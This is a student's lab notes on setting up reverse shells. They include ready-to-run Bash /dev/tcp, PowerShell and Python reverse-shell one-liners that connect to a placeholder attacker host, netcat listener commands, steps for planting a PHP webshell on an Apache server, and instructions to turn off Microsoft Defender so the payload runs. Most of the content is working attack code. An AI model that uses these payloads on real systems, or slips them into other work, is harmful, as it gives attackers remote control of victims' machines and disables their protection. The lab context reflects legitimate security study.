## Basic Needs for a Reverse Shell
* Access to running commands or putting files on a Target
* A Host that can use an nc listener.
* The IP of the host running the nc listener
* The port you are listening on via the nc listener.

## Bash Reverse Shell on Linux
* On your machine create a nc listener,
```
nc -nlvp <port_number>
```
* <port_number> is the port you are listening on (choose a port that is not used by any services and that is most likely never used)
* On the Target machine run the following,
```
/bin/bash -i >& /dev/tcp/<ip_address>/<port_number> ->&1
```
* <port_number> is the port the nc listener is listening on
* <ip_address> is the IP address of the machine with the nc listener listening.

## Web Reverse Shell on Apache and Linux
* On your machine create an nc listener,
```
nc -nlvp <port_number>
```
* Put your reverse shell on the target machine
    * I used the reverse shell PHP file in /usr/share/webshells/php/.
    * To have this script work you have to change two lines (it indicates which ones in the file), they are the IP and port
    * Set the IP to the machine with the nc listener, and set the port to the port the nc listener is listening on.
* Once the rev shell is placed on the machine access it via the website.
* Once clicked or accessed you will have connection via the nc listener.

## Windows Powershell Reverse Shell
* On your machine create an nc listener,
```
nc -nlvp <port_number>
```
* On the windows machine run the following via CMD,
```
powershell -c "$client = New-Object System.Net.Sockets.TCPClient('ATTACKERIP',ATTACKERPORT); $stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0}; while(($i = $stream.Read($bytes, 0, $bytes.length)) -ne 0){;$data= (New-Object -TypeName System.Text.ASCIIENcoding).GetString($bytes,0,$i);$sendback = (iex $data 2>&1 | Out-String);$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"
```
* You need to change the following
    * ATTACKERIP = IP of machine running nc listener
    * ATTACKERPORT = Port nc listener is listening on
* You also need to disable Microsoft Defender. You can do so by doing the following
    * Search for Windows Security
    * In Windows Security select Virus and Threat Protection
    * In here turn Real Time Protection off
    * Answer yes to any prompts that are displayed
* Once windows defender is disabled and the command above has the appropriate IP and port you can run it and you will get access to powershell on the windows machine via the nc listener.

## Python Reverse Shell
* There are various ways of executing a reverse shell, and the website attached [here](https://oscp.infosecsanyam.in/shells/linux-reverse-shell-one-liner) outlines reverse shells in various languages.
* This is where I got the python reverse shell I used in this lab.
* As usual the first step is to create an nc listener
```
nc -nlvp <port_number>
```
* Then on the target machine (in our case it was a linux machine) run the following python one-liner,
```
python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("<ip_address>",<port_number>));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call(["/bin/sh","-i"]);'
```
* You will need to change the following in the command to be accurate for you
    * <ip_address> needs to be the IP of the machine running the nc listener
    * <port_number> needs to be the port that is being listed to via the nc listener.

## Reflection
* Reverse shells were a new concept to me and I can see exactly why they are so important and effective.
* I am curious if reverse shells are capable of going through more locked-down devices/networks and if this would require modification or further development to the basic reverse shells used within this lab.